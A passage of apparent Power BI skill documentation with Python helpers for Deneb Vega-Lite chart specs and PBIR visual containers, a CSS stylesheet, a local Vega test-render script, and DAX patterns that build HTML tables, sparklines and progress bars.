                {"type": "formula", "as": "Category", "expr": _d(category)},
                {"type": "formula", "as": "v", "expr": f"abs({_d(amount)}) / {scale}"},
                {"type": "formula", "as": "ord", "expr": "0"}, {"type": "filter", "expr": "datum.v > 0"},
                {"type": "project", "fields": ["side", "Category", "v", "ord"]}]},
            {"name": "bal", "source": "flows", "transform": [
                {"type": "formula", "as": "r", "expr": "datum.side == 'left' ? datum.v : 0"},
                {"type": "formula", "as": "e", "expr": "datum.side == 'right' ? datum.v : 0"},
                {"type": "aggregate", "ops": ["sum", "sum"], "fields": ["r", "e"], "as": ["R", "E"]},
                {"type": "formula", "as": "d", "expr": "datum.R - datum.E"},
                {"type": "formula", "as": "side", "expr": "datum.d >= 0 ? 'right' : 'left'"},
                {"type": "formula", "as": "Category", "expr": "datum.d >= 0 ? 'Surplus' : 'Deficit'"},
                {"type": "formula", "as": "v", "expr": "abs(datum.d)"}, {"type": "formula", "as": "ord", "expr": "1"},
                {"type": "filter", "expr": "datum.v > 0.001"},
                {"type": "project", "fields": ["side", "Category", "v", "ord"]}]},
            {"name": "all", "source": ["flows", "bal"]},
            {"name": "meta", "source": "all", "transform": [
                {"type": "aggregate", "groupby": ["side"], "ops": ["sum", "count"], "fields": ["v", None], "as": ["T", "n"]},
                {"type": "aggregate", "ops": ["max", "max"], "fields": ["T", "n"], "as": ["T", "N"]}]},
            {"name": "nodes", "source": "all", "transform": [
                {"type": "stack", "groupby": ["side"], "field": "v", "sort": {"field": ["ord", "v"], "order": ["ascending", "descending"]}, "as": ["s0", "s1"]},
                {"type": "window", "groupby": ["side"], "sort": {"field": ["ord", "v"], "order": ["ascending", "descending"]}, "ops": ["row_number"], "as": ["rk"]},
                {"type": "formula", "as": "nx", "expr": "datum.side == 'left' ? 0 : xR"},
                {"type": "formula", "as": "ny0", "expr": "(datum.s0 + (datum.rk - 1) * gapV) * k"},
                {"type": "formula", "as": "ny1", "expr": "(datum.s1 + (datum.rk - 1) * gapV) * k"},
                {"type": "formula", "as": "my", "expr": "(midOff + (datum.s0 + datum.s1) / 2) * k"},
                {"type": "formula", "as": "sx", "expr": "datum.side == 'left' ? nodeW : xM + nodeW"},
                {"type": "formula", "as": "sy", "expr": "datum.side == 'left' ? (datum.ny0 + datum.ny1) / 2 : datum.my"},
                {"type": "formula", "as": "tx", "expr": "datum.side == 'left' ? xM : xR"},
                {"type": "formula", "as": "ty", "expr": "datum.side == 'left' ? datum.my : (datum.ny0 + datum.ny1) / 2"},
                {"type": "formula", "as": "w", "expr": "max(datum.v * k, 1)"},
                {"type": "linkpath", "sourceX": "sx", "sourceY": "sy", "targetX": "tx", "targetY": "ty", "orient": "horizontal", "shape": "diagonal"},
                {"type": "formula", "as": "lbl", "expr": f"datum.Category + '  ' + {fmt}"}]}],
        "marks": [
            {"type": "path", "from": {"data": "nodes"}, "encode": {
                "update": {"path": {"field": "path"}, "stroke": {"signal": color}, "strokeOpacity": {"value": 0.32},
                           "strokeWidth": {"field": "w"}, "tooltip": {"signal": f"{{'Flow': datum.Category, 'Amount': {fmt}}}"}},
                "hover": {"strokeOpacity": {"value": 0.6}}}},
            {"type": "rect", "from": {"data": "nodes"}, "encode": {"update": {
                "x": {"field": "nx"}, "width": {"signal": "nodeW"}, "y": {"field": "ny0"}, "y2": {"field": "ny1"},
                "fill": {"signal": color}, "cornerRadius": {"value": 2}}}},
            {"type": "rect", "encode": {"update": {
                "x": {"signal": "xM"}, "width": {"signal": "nodeW"}, "y": {"signal": "midOff * k"},
                "y2": {"signal": "(midOff + total) * k"}, "fill": {"value": "#004077"}, "cornerRadius": {"value": 2}}}},
            {"type": "text", "encode": {"update": {
                "x": {"signal": "xM + nodeW / 2"}, "y": {"signal": "midOff * k - 6"}, "align": {"value": "center"},
                "text": {"signal": f"'{mid_label}  ' + format(total, '$,.1f') + '{suffix}'"}, "fontSize": {"value": 11},
                "fontWeight": {"value": "bold"}, "fill": {"value": "#004077"}}}},
            {"type": "text", "from": {"data": "nodes"}, "encode": {"update": {
                "x": {"signal": "datum.side == 'left' ? datum.nx + nodeW + 5 : datum.nx - 5"},
                "y": {"signal": "(datum.ny0 + datum.ny1) / 2"}, "baseline": {"value": "middle"},
                "align": {"signal": "datum.side == 'left' ? 'left' : 'right'"},
                "text": {"signal": "datum.ord == 1 || datum.ny1 - datum.ny0 >= 7 ? datum.lbl : ''"}, "fontSize": {"value": 10.5},
                "fontWeight": {"signal": "datum.ord == 1 ? 'bold' : 'normal'"},
                "fill": {"signal": "datum.ord == 1 ? (datum.Category == 'Deficit' ? '#C41424' : '#2E7D32') : '#1A1A1A'"}}}}]}


def marimekko(column, segment, value, gap=0.008):
    """Marimekko: column width = the column's share of the total; blocks = each segment's share within the column."""
    col_, seg_ = fld(column), fld(segment)
    return {"$schema": VL, "data": {"name": "dataset"},
            "transform": [
                {"calculate": _d(value), "as": "v"},
                {"filter": f"datum.v > 0 && isValid(datum['{col_}']) && datum['{col_}'] != ''"},
                {"joinaggregate": [{"op": "sum", "field": "v", "as": "colTotal"}], "groupby": [col_]},
                {"stack": "v", "groupby": [], "as": ["a0", "a1"], "offset": "normalize",
                 "sort": [{"field": "colTotal", "order": "descending"}, {"field": col_, "order": "ascending"}, {"field": seg_, "order": "ascending"}]},
                {"window": [{"op": "min", "field": "a0", "as": "x0"}, {"op": "max", "field": "a1", "as": "x1"}], "groupby": [col_], "frame": [None, None]},
                {"window": [{"op": "dense_rank", "as": "fr"}], "frame": [None, None], "sort": [{"field": "x0", "order": "ascending"}]},
                {"stack": "v", "groupby": [col_], "as": ["y0", "y1"], "offset": "normalize", "sort": [{"field": seg_, "order": "ascending"}]},
                {"joinaggregate": [{"op": "max", "field": "fr", "as": "nf"}]},
                {"calculate": f"(datum.x0 + (datum.fr - 1) * {gap}) / (1 + (datum.nf - 1) * {gap})", "as": "nx0"},
                {"calculate": f"(datum.x1 + (datum.fr - 1) * {gap}) / (1 + (datum.nf - 1) * {gap})", "as": "nx1"},
                {"calculate": "(datum.nx0 + datum.nx1) / 2", "as": "xc"}, {"calculate": "(datum.y0 + datum.y1) / 2", "as": "yc"},
                {"calculate": "datum.x1 - datum.x0", "as": "colShare"}, {"calculate": "datum.y1 - datum.y0", "as": "segShare"}],
            "layer": [
                {"mark": {"type": "rect", "stroke": "#FFFFFF", "strokeWidth": 1},
                 "encoding": {"x": {"field": "nx0", "type": "quantitative", "scale": {"domain": [0, 1]}, "axis": None}, "x2": {"field": "nx1"},
                              "y": {"field": "y0", "type": "quantitative", "scale": {"domain": [0, 1]}, "axis": {"format": ".0%", "tickCount": 5}},
                              "y2": {"field": "y1"}, "color": {"field": seg_, "type": "nominal", "title": None},
                              "tooltip": [{"field": col_}, {"field": seg_}, {"field": "segShare", "title": "Share of column", "format": ".0%"},
                                          {"field": "colShare", "title": "Column share of total", "format": ".0%"}]}},
                {"transform": [{"filter": "datum.segShare > 0.07 && datum.colShare > 0.12"}],
                 "mark": {"type": "text", "color": "#FFFFFF", "fontSize": 10.5, "fontWeight": "bold"},
                 "encoding": {"x": {"field": "xc", "type": "quantitative"}, "y": {"field": "yc", "type": "quantitative"},
                              "text": {"field": "segShare", "format": ".0%"}}},
                {"transform": [{"aggregate": [{"op": "min", "field": "xc", "as": "xc"}, {"op": "max", "field": "colShare", "as": "cs"}], "groupby": [col_]},
                               {"calculate": f"datum['{col_}'] + ' ' + format(datum.cs, '.0%')", "as": "fl"}, {"filter": "datum.cs < 0.25"}],
                 "mark": {"type": "text", "angle": 270, "align": "left", "baseline": "middle", "dx": 6, "fontSize": 10.5, "fontWeight": "bold", "color": INK},
                 "encoding": {"x": {"field": "xc", "type": "quantitative"}, "y": {"datum": 0, "type": "quantitative"}, "text": {"field": "fl"}}},
                {"transform": [{"aggregate": [{"op": "min", "field": "nx0", "as": "nx0"}, {"op": "max", "field": "colShare", "as": "cs"}], "groupby": [col_]},
                               {"calculate": f"datum['{col_}'] + ' · ' + format(datum.cs, '.0%')", "as": "fl"}, {"filter": "datum.cs >= 0.25"}],
                 "mark": {"type": "text", "align": "left", "baseline": "top", "dx": 6, "dy": 5, "fontSize": 11, "fontWeight": "bold", "color": "#FFFFFF"},
                 "encoding": {"x": {"field": "nx0", "type": "quantitative"}, "y": {"datum": 1, "type": "quantitative"}, "text": {"field": "fl"}}}]}


# ---------------------------------------------------------------- trends

def streamgraph(x, series, value):
    """Centred stacked area (streamgraph): how a mix changes over time."""
    return {"$schema": VL, "data": {"name": "dataset"},
            "transform": [{"calculate": _d(value), "as": "v"}, {"filter": "isValid(datum.v) && datum.v > 0"}],
            "mark": {"type": "area", "interpolate": "basis", "opacity": 0.92},
            "encoding": {"x": dict(_x(x), scale={"padding": 0}),
                         "y": {"field": "v", "type": "quantitative", "aggregate": "sum", "stack": "center", "axis": None},
                         "color": {"field": fld(series), "type": "nominal", "title": None},
                         "order": {"field": "v", "aggregate": "sum", "sort": "descending"},
                         "tooltip": [{"field": fld(x)}, {"field": fld(series)}, {"field": "v", "aggregate": "sum", "format": ",.0f", "title": "Value"}]}}


def annotated_line(x, value, note, threshold=None, threshold_label="Minimum", shade=None, ymax=None):
    """Line chart with the story written on it. note: a text field, '|' for line breaks, '' for no note
    (compute it in DAX or in a calculate transform). threshold: optional field for a dashed red rule.
    shade: optional boolean field; those periods get a red band. Notes alternate between two heights."""
    ys = {"type": "quantitative"}
    if ymax:
        ys["scale"] = {"domain": [0, ymax]}
    notes = [{"filter": f"isValid({_d(note)}) && {_d(note)} != ''"},
             {"window": [{"op": "row_number", "as": "nr"}], "sort": [{"field": fld(x), "order": "ascending"}]},
             {"joinaggregate": [{"op": "max", "field": "v", "as": "vmax"}]},
             {"calculate": "datum.vmax * (datum.nr % 2 == 1 ? 1.12 : 0.92)", "as": "ly"}]
    layers = []
    if shade:
        layers.append({"transform": [{"filter": _d(shade)}], "mark": {"type": "bar", "color": "#F2B8B5", "opacity": 0.55, "width": {"band": 1}},
                       "encoding": {"x": _x(x), "y": {"value": 0}, "y2": {"value": {"expr": "height"}}}})
    if threshold:
        layers += [{"mark": {"type": "rule", "color": "#C41424", "strokeDash": [5, 4], "strokeWidth": 1.5},
                    "encoding": {"y": dict(ys, aggregate="max", field=fld(threshold))}},
                   {"mark": {"type": "text", "align": "left", "dx": 4, "dy": -6, "fontSize": 10, "color": "#C41424"},
                    "encoding": {"x": {"value": 2}, "y": dict(ys, aggregate="max", field=fld(threshold)), "text": {"value": threshold_label}}}]
    layers += [
        {"mark": {"type": "line", "color": "#004077", "strokeWidth": 2.5, "point": {"filled": True, "color": "#004077", "size": 40}},
         "encoding": {"x": _x(x), "y": dict(ys, field="v", title=None)}},
        {"transform": notes, "mark": {"type": "rule", "color": "#8A8886", "strokeDash": [2, 2]},
         "encoding": {"x": _x(x), "y": dict(ys, field="v"), "y2": {"field": "ly"}}},
        {"transform": notes, "mark": {"type": "text", "lineBreak": "|", "baseline": "bottom", "fontSize": 10, "fontWeight": "bold",
                                      "dy": -2, "lineHeight": 12, "color": "#004077"},
         "encoding": {"x": _x(x), "y": dict(ys, field="ly"), "text": {"field": fld(note)}}}]
    return {"$schema": VL, "data": {"name": "dataset"}, "transform": [{"calculate": _d(value), "as": "v"}], "layer": layers}


# ---------------------------------------------------------------- distributions

def box_plot(group, value, fmt=".0%", domain=None):
    """Box plot per group with every row as a jittered dot. Jitter uses Deneb's __row__ field so it is stable.
    xOffset is measured from the start of the band: keep its default range and narrow the domain instead."""
    yv = {"field": "v", "type": "quantitative", "title": None, "axis": {"format": fmt, "tickCount": 6}}
    if domain:
        yv["scale"] = {"domain": domain}
    x = {"field": fld(group), "type": "nominal", "title": None, "sort": {"op": "max", "field": "med", "order": "descending"},
         "axis": {"labelAngle": 0, "labelLimit": 90, "labelFontSize": 10}}
    return {"$schema": VL, "data": {"name": "dataset"},
            "transform": [{"calculate": _d(value), "as": "v"}, {"filter": "isValid(datum.v)"},
                          {"joinaggregate": [{"op": "median", "field": "v", "as": "med"}], "groupby": [fld(group)]},
                          {"calculate": "2 * ((abs(sin(datum.__row__ * 12.9898 + 78.233)) * 43758.5453) % 1) - 1", "as": "jit"}],
            "layer": [
                {"mark": {"type": "boxplot", "extent": 1.5, "size": 26, "clip": True, "opacity": 0.85,
                          "median": {"color": "#FFFFFF", "strokeWidth": 2}, "outliers": False},
                 "encoding": {"x": x, "y": yv, "color": {"field": fld(group), "type": "nominal", "legend": None}}},
                {"mark": {"type": "point", "filled": True, "size": 14, "opacity": 0.55, "color": "#3B3A39", "clip": True},
                 "encoding": {"x": x, "y": yv, "xOffset": {"field": "jit", "type": "quantitative", "scale": {"domain": [-3, 3]}}}}]}


def violin(group, value, extent, bandwidth, width=150, height=160, fmt=".0%"):
    """Violin per group (mirrored density) with a slim box plot inside. Faceted, so the width per violin is fixed
    and autosize is 'pad' (fit doesn't apply to facets)."""
    g, v = fld(group), fld(value)
    return {"$schema": VL, "data": {"name": "dataset"}, "autosize": {"type": "pad"},
            "facet": {"column": {"field": g, "type": "nominal", "title": None,
                                 "header": {"labelOrient": "bottom", "labelFontSize": 10.5, "labelColor": INK, "labelFontWeight": "bold"}}},
            "spacing": 0,
            "spec": {"width": width, "height": height, "layer": [
                {"transform": [{"density": v, "groupby": [g], "extent": extent, "bandwidth": bandwidth, "as": ["val", "density"]}],
                 "mark": {"type": "area", "orient": "horizontal", "opacity": 0.75, "clip": True},
                 "encoding": {"y": {"field": "val", "type": "quantitative", "title": None, "scale": {"domain": extent}, "axis": {"format": fmt}},
                              "x": {"field": "density", "type": "quantitative", "stack": "center", "impute": None, "title": None, "axis": None},
                              "color": {"field": g, "type": "nominal", "legend": None}}},
                {"mark": {"type": "boxplot", "extent": "min-max", "size": 9, "color": INK, "clip": True,
                          "median": {"color": "#FFFFFF", "strokeWidth": 2}, "rule": {"color": INK}},
                 "encoding": {"y": {"field": v, "type": "quantitative", "scale": {"domain": extent}}}}]},
            "resolve": {"scale": {"x": "independent"}}}
~~~~~

### B. `references/custom-visuals/pbir_custom_visuals.py`

~~~~~python
"""PBIR helpers for Deneb and HTML Content Secure visuals (taken from a generator that passed
`powerbi-report-author validate` with 0 errors and rendered in Power BI Desktop).

Use these only when no built-in visual (or built-in visual + SVG measure) can do the job.
Keep the dashboard skill's layout and theme: pass the theme's colours and fonts in.
"""
import hashlib
import json

DENEB = "deneb7E15AEF80B9E4D4F8E12924291ECE89A"                 # Deneb, AppSource (certified)
HTML_SECURE = "htmlContent443BE3AD55E043BF878BED274D3A6865"      # HTML Content Secure (certified). Never the ...6855 edition.
VC_SCHEMA = "https://developer.microsoft.com/json-schemas/fabric/item/report/definition/visualContainer/2.9.0/schema.json"


def hid(*parts):
    """Stable 20-character PBIR object name."""
    return hashlib.sha1("|".join(parts).encode("utf-8")).hexdigest()[:20]


def lit(v):
    """PBIR literal: booleans bare, numbers with D, strings single-quoted with ' doubled."""
    if isinstance(v, bool):
        s = "true" if v else "false"
    elif isinstance(v, (int, float)):
        s = f"{v}D"
    else:
        s = "'" + str(v).replace("'", "''") + "'"
    return {"expr": {"Literal": {"Value": s}}}


def solid(hex_):
    return {"solid": {"color": lit(hex_)}}


def col(table, column):
    return {"field": {"Column": {"Expression": {"SourceRef": {"Entity": table}}, "Property": column}},
            "queryRef": f"{table}.{column}", "nativeQueryRef": column}


def mea(table, measure):
    return {"field": {"Measure": {"Expression": {"SourceRef": {"Entity": table}}, "Property": measure}},
            "queryRef": f"{table}.{measure}", "nativeQueryRef": measure}


def flt(table, column, values, negate=False, owner=""):
    """Categorical visual filter. Pass owner (e.g. the visual key) so names stay unique across the report:
    the validator warns on duplicate filter names."""
    cond = {"In": {"Expressions": [{"Column": {"Expression": {"SourceRef": {"Source": "f"}}, "Property": column}}],
                   "Values": [[{"Literal": {"Value": "'" + v + "'"}}] for v in values]}}
    if negate:
        cond = {"Not": {"Expression": cond}}
    return {"name": "Filter" + hid(owner, table, column, *values, str(negate)),
            "field": {"Column": {"Expression": {"SourceRef": {"Entity": table}}, "Property": column}},
            "type": "Categorical",
            "filter": {"Version": 2, "From": [{"Name": "f", "Entity": table, "Type": 0}], "Where": [{"Condition": cond}]},
            "howCreated": "User"}


def container_objects(title=None, title_color="#004077", title_font="Segoe UI Semibold", card=True):
    """Container formatting. card=True: white card with a light border (match the skill's card style);
    card=False: transparent, no padding, no header icons (for HTML that draws its own tiles)."""
    if not card:
        z = lit(0)
        return {"title": [{"properties": {"show": lit(False)}}], "subTitle": [{"properties": {"show": lit(False)}}],
                "background": [{"properties": {"show": lit(False)}}], "border": [{"properties": {"show": lit(False)}}],
                "padding": [{"properties": {"top": z, "bottom": z, "left": z, "right": z}}],
                "visualHeader": [{"properties": {"show": lit(False)}}]}
    o = {"subTitle": [{"properties": {"show": lit(False)}}],
         "background": [{"properties": {"show": lit(True), "color": solid("#FFFFFF")}}],
         "border": [{"properties": {"show": lit(True), "color": solid("#E8E8E8"), "radius": lit(8)}}]}
    o["title"] = [{"properties": {"show": lit(True), "text": lit(title), "fontSize": lit(13), "fontColor": solid(title_color),
                                  "fontFamily": lit(title_font)}}] if title else [{"properties": {"show": lit(False)}}]
    return o


def deneb_visual(spec, config, fields, provider="vegaLite", title=None, tooltips=True):
    """visual block for a Deneb visual. spec/config are dicts; fields are col()/mea() projections (all in one 'dataset' role).
    The whole spec becomes one single-quoted literal, so ' inside it is doubled automatically by lit()."""
    vega = {"provider": lit(provider), "version": lit("6.4.1" if provider == "vegaLite" else "6.2.0"),
            "jsonSpec": lit(json.dumps(spec, ensure_ascii=False, separators=(",", ":"))),
            "jsonConfig": lit(json.dumps(config, ensure_ascii=False, separators=(",", ":"))),
            "renderMode": lit("svg"), "isNewDialogOpen": lit(False), "enableTooltips": lit(tooltips),
            "enableContextMenu": lit(True), "enableSelection": lit(False), "enableHighlight": lit(False)}
    return {"visualType": DENEB, "query": {"queryState": {"dataset": {"projections": fields}}},
            "objects": {"vega": [{"properties": vega}]}, "visualContainerObjects": container_objects(title),
            "drillFilterOtherVisuals": True}


def html_visual(measure_table, measure, css, title=None, card=False):
    """visual block for HTML Content Secure bound to one measure that returns HTML.
    css MUST be non-empty: without a custom stylesheet the Secure edition overrides inline colours and fonts.
    Collapse it to one line and strip /* comments */ first."""
    return {"visualType": HTML_SECURE,
            "query": {"queryState": {"content": {"projections": [mea(measure_table, measure)]}}},
            "objects": {"contentFormatting": [{"properties": {"format": lit("html"), "showRawHtml": lit(False), "noDataMessage": lit("")}}],
                        "stylesheet": [{"properties": {"stylesheet": lit(css)}}]},
            "visualContainerObjects": container_objects(title, card=card or bool(title)), "drillFilterOtherVisuals": True}


def container(name, x, y, w, h, z, visual, filters=None):
    """Full visual.json content."""
    c = {"$schema": VC_SCHEMA, "name": name,
         "position": {"x": x, "y": y, "z": z, "height": h, "width": w, "tabOrder": z}, "visual": visual}
    if filters:
        c["filterConfig"] = {"filters": filters}
    return c


def register(report_json):
    """Add both visuals to report.json publicCustomVisuals (keep any already listed)."""
    ids = report_json.setdefault("publicCustomVisuals", [])
    for v in (DENEB, HTML_SECURE):
        if v not in ids:
            ids.append(v)
    return report_json
~~~~~

### B. `references/custom-visuals/custom_visuals.css`

~~~~~css
/* Base stylesheet for HTML Content Secure visuals. Paste into each visual's Custom stylesheet setting
   (required: without it the Secure edition overrides inline colours and fonts). Swap the colours for the
   dashboard skill's theme tokens; these are the Acadia house values. */
#htmlContent { font-family: Arial, Helvetica, sans-serif; color: #1A1A1A; font-size: 12px; line-height: 1.35; }
#htmlContent * { box-sizing: border-box; }
#htmlContent p { margin: 0; }

/* Notes */
.note { color: #3B3A39; font-size: 11.5px; }
.note p { margin: 0 0 6px; }
.note b { color: #004077; }

/* Tables: sticky header, heat classes h0 (worst) .. h4 (best) */
table.t { border-collapse: separate; border-spacing: 0; width: 100%; font-size: 11.5px; }
.t th { background: #004077; color: #FFFFFF; font-weight: 700; padding: 6px 8px; text-align: right; position: sticky; top: 0; z-index: 1; white-space: nowrap; }
.t td { padding: 4px 8px; text-align: right; border-bottom: 1px solid #EDEBE9; white-space: nowrap; }
.t .l { text-align: left; }
.t td.w { white-space: normal; }
.t tr.tot td { font-weight: 700; border-top: 1px solid #8A8886; }
.t tr td.h0 { background: #F2B8B5; }
.t tr td.h1 { background: #F9DDDB; }
.t tr td.h2 { background: #F5F6F8; }
.t tr td.h3 { background: #D9EBD3; }
.t tr td.h4 { background: #B7DCAB; }
.met { color: #2E7D32; font-weight: 700; }
.miss { color: #C41424; font-weight: 700; }

/* Inline SVG sparkline (see the DAX spark pattern) */
.sp { width: 80px; height: 20px; display: block; margin-left: auto; }
.sp polyline { fill: none; stroke: #004077; stroke-width: 1.5; }

/* Expandable list: <details>/<summary>, no script */
.kx details { border-bottom: 1px solid #EDEBE9; }
.kx details[open] { background: #F5F6F8; }
.kx summary { display: flex; align-items: center; gap: 10px; padding: 5px 6px; cursor: pointer; list-style: none; }
.kx summary::-webkit-details-marker { display: none; }
.kx summary::before { content: '\25B8'; color: #004077; width: 10px; }
.kx details[open] summary::before { content: '\25BE'; }
.kx .nm { flex: 1; font-weight: 700; }
.kx .vl { font-weight: 700; width: 86px; text-align: right; padding-right: 14px; }
.kx .bd { padding: 0 10px 8px 26px; color: #3B3A39; font-size: 11.5px; }

/* Stepper / progress tracker */
.track { height: 12px; background: #EDEBE9; border-radius: 6px; overflow: hidden; }
.fill { height: 100%; border-radius: 6px; background: #004077; }
.steps { list-style: none; display: grid; grid-template-columns: repeat(4, 1fr); margin: 6px 0 0; padding: 0; }
.steps li { position: relative; text-align: center; padding: 0 6px; }
.steps li::before { content: ''; position: absolute; top: 12px; left: -50%; width: 100%; height: 3px; background: #D2D0CE; }
.steps li:first-child::before { display: none; }
.steps li.done::before, .steps li.doing::before { background: #59A14F; }
.steps .dot { position: relative; z-index: 1; display: inline-flex; align-items: center; justify-content: center; width: 26px; height: 26px; border-radius: 50%; background: #FFFFFF; border: 3px solid #D2D0CE; color: #605E5C; font-weight: 700; }
.steps li.done .dot { background: #59A14F; border-color: #59A14F; color: #FFFFFF; }
.steps li.doing .dot { border-color: #004077; color: #004077; }
.steps b { display: block; font-size: 11px; line-height: 1.2; margin-top: 3px; }
.steps small { display: block; font-size: 10.5px; color: #605E5C; }
~~~~~

### B. `references/custom-visuals/vega-test.mjs`

~~~~~javascript
// Local check for Deneb specs before they go into a report: compiles Vega-Lite, runs the dataflow, renders SVG.
// Setup (in a scratch folder, not in the project):  npm init -y && npm install vega@6 vega-lite@6
// Input JSON: {"config": {...}, "tests": [{"name": "...", "provider": "vegaLite"|"vega", "spec": {...}, "data": [rows]}]}
// Rows must use the field names Deneb delivers (run them through fld()). Run:  node vega-test.mjs specs.json
import * as vega from 'vega';
import * as vl from 'vega-lite';
import fs from 'fs';

const { config, tests } = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
for (const t of tests) {
  try {
    let spec = JSON.parse(JSON.stringify(t.spec));
    if (t.provider === 'vegaLite') {
      if (!spec.facet && !spec.spec) { spec.width = 560; spec.height = 260; }   // Deneb sizes these to the visual
      spec = vl.compile(spec, { config }).spec;
    } else {
      // Deneb provides these signals; stand in for them here
      spec.signals = [{ name: 'pbiContainerWidth', value: 600 }, { name: 'pbiContainerHeight', value: 280 }, ...(spec.signals || [])];
      spec.config = config;
    }
    const view = new vega.View(vega.parse(spec), { renderer: 'none', logLevel: vega.Warn });
    view.data('dataset', t.data);
    await view.runAsync();
    const svg = await view.toSVG();
    fs.writeFileSync(`out_${t.name}.svg`, svg);   // open in a browser, or grep it for labels
    console.log(`${t.name}: OK (${svg.length} bytes)`);
  } catch (e) {
    console.log(`${t.name}: ERROR ${e.message}`);
  }
}
// Notes: an SVG is one long line, so count elements with a regex, not grep -c. WARN lines (for example a dropped
// sort) mean the spec ran but something was ignored: fix them too.
~~~~~

---

## Appendix C. DAX patterns for HTML Content

Write this block to `<skill>/references/custom-visuals/dax-html-patterns.md`.

### C. `references/custom-visuals/dax-html-patterns.md`

~~~~~markdown
# DAX patterns for HTML Content Secure

Use these only when no built-in visual can do the job; see the decision table in `custom-visuals.md`. Each measure returns one HTML string, and the visual binds that single measure to its **Values** (`content`) role. Styling comes from class names in the shared stylesheet (`custom_visuals.css`), not inline styles, because that keeps the strings short.

Replace the placeholders: `'Dim'[Item]`, `'Dim'[Item Sort]`, `[Value]`, `[Value Display]`, `[Value Color]`, `[Heat]` (0 = worst … 1 = best), and `'Date'[Year]` / `'Date'[Year Label]`.

## Rules
- **Escape text from the model:** `SUBSTITUTE ( SUBSTITUTE ( <text>, "&", "&amp;" ), "<", "&lt;" )`.
- **Inside `CONCATENATEX`, refer to the row's columns directly** (`'Dim'[Item]`), not `SELECTEDVALUE ( 'Dim'[Item] )`. A row context is not a filter context, so `SELECTEDVALUE` returns blank. Measure references are fine, because they trigger context transition. A nested iterator transitions both row contexts.
- **Use single quotes for HTML attributes** inside DAX strings, so the DAX `"` never needs escaping.
- **`FORMAT ( x, "0.0" )` follows the model culture.** With `en-CA`, the decimal is `.`, which SVG coordinates need.
- **Keep each measure under about 30,000 characters.** Use class names in cells. A 40-row × 10-year table with sparklines came to about 21,000.
- **`VAR … RETURN` can sit inside a larger expression** (`"a" & ( VAR x = 1 RETURN x ) & "b"`), and inside `CALCULATE`'s first argument.
- **Watch reserved words for variables:** `kpi`, `before`, `cell` and `goal` fail silently, so prefix variables with `__`.
- **Don't apply `LOWER()` to whole sentences.** It lowercases month names too. Use `SUBSTITUTE` on the part you mean.

## Heat class
```dax
SWITCH ( TRUE (), ISBLANK ( __h ), "", __h < 0.2, "h0", __h < 0.4, "h1", __h < 0.6, "h2", __h < 0.8, "h3", "h4" )
```

## Ten-year sparkline (inline SVG) for the row in context
```dax
VAR __pts = FILTER ( ADDCOLUMNS ( SUMMARIZE ( ALL ( 'Date' ), 'Date'[Year] ), "@v", [Value] ), NOT ISBLANK ( [@v] ) )
VAR __lo = MINX ( __pts, [@v] )
VAR __hi = MAXX ( __pts, [@v] )
VAR __y0 = MINX ( __pts, 'Date'[Year] )
VAR __y1 = MAXX ( __pts, 'Date'[Year] )
VAR __xy = ADDCOLUMNS ( __pts, "@x", 4 + 70 * DIVIDE ( 'Date'[Year] - __y0, __y1 - __y0, 0.5 ), "@y", 17 - 14 * DIVIDE ( [@v] - __lo, __hi - __lo, 0.5 ) )
VAR __poly = CONCATENATEX ( __xy, FORMAT ( [@x], "0.0" ) & "," & FORMAT ( [@y], "0.0" ), " ", 'Date'[Year], ASC )
VAR __lx = MAXX ( FILTER ( __xy, 'Date'[Year] = __y1 ), [@x] )
VAR __ly = MAXX ( FILTER ( __xy, 'Date'[Year] = __y1 ), [@y] )
RETURN IF ( COUNTROWS ( __pts ) > 1, "<svg class='sp' viewBox='0 0 80 20'><polyline points='" & __poly & "'/><circle cx='" & FORMAT ( __lx, "0.0" ) & "' cy='" & FORMAT ( __ly, "0.0" ) & "' r='2.8' fill='" & [Value Color] & "'/></svg>" )
```

## Heat table with a sparkline column (rows × years)
Prefer a native matrix with background conditional formatting and the matrix's own sparklines. Use this only when the layout can't be done natively.
```dax
VAR __head = CONCATENATEX ( SUMMARIZE ( 'Date', 'Date'[Year], 'Date'[Year Label] ), "<th>" & 'Date'[Year Label] & "</th>", "", 'Date'[Year], ASC )
VAR __rows = CONCATENATEX (
    SUMMARIZE ( 'Dim', 'Dim'[Item], 'Dim'[Item Sort] ),
    VAR __cells = CONCATENATEX ( SUMMARIZE ( 'Date', 'Date'[Year] ),
        VAR __h = [Heat]
        RETURN "<td class='" & SWITCH ( TRUE (), ISBLANK ( __h ), "", __h < 0.2, "h0", __h < 0.4, "h1", __h < 0.6, "h2", __h < 0.8, "h3", "h4" ) & "'>" & [Value Display] & "</td>",
        "", 'Date'[Year], ASC )
    VAR __sp = /* paste the sparkline pattern here */ ""
    RETURN "<tr><td class='l'>" & SUBSTITUTE ( SUBSTITUTE ( 'Dim'[Item], "&", "&amp;" ), "<", "&lt;" ) & "</td>" & __cells & "<td>" & __sp & "</td></tr>",
    "", 'Dim'[Item Sort], ASC )
RETURN "<table class='t'><thead><tr><th class='l'>Item</th>" & __head & "<th>Trend</th></tr></thead><tbody>" & __rows & "</tbody></table>"
```
If the source data flags every row as a total, ignore the flag (`VAR __allTot = COUNTROWS ( FILTER ( __rows, [Is Total] ) ) = COUNTROWS ( __rows )`). Otherwise every row renders bold.

## Expandable list (no native equivalent)
```dax
VAR __rows = CONCATENATEX ( SUMMARIZE ( 'Dim', 'Dim'[Item], 'Dim'[Item Sort], 'Dim'[Definition] ),
    "<details><summary><span class='nm'>" & 'Dim'[Item] & "</span><span class='vl' style='color:" & [Value Color] & "'>" & COALESCE ( [Value Display], "–" ) & "</span></summary><div class='bd'>" & 'Dim'[Definition] & "</div></details>",
    "", 'Dim'[Item Sort], ASC )
RETURN "<div class='kx'>" & __rows & "</div>"
```
Readers click a row to open it. In Desktop's edit mode, the first click selects the visual and the second opens the row.

## Countdown bar (for example, days left until a deadline)
Prefer a native card with an SVG-measure progress bar (the `powerbi-svg-databar-function` skill). This HTML version suits a multi-part tile.
```dax
VAR __start = DATE ( 2026, 1, 1 )   -- sample dates: take real ones from the model
VAR __end = DATE ( 2026, 12, 31 )
VAR __pct = MAX ( 0, MIN ( 1, DIVIDE ( TODAY () - __start, __end - __start ) ) )
VAR __left = MAX ( 0, INT ( __end - TODAY () ) )
RETURN "<div class='track'><div class='fill' style='width:" & FORMAT ( __pct * 100, "0" ) & "%'></div></div><div class='note'>" & __left & " days left</div>"
```
To take the end date from a note's text: `IFERROR ( DATEVALUE ( MID ( __text, SEARCH ( "until ", __text, 1, 0 ) + 6, 40 ) ), BLANK () )`.

## Stepper (multi-step status; no native equivalent)
```dax
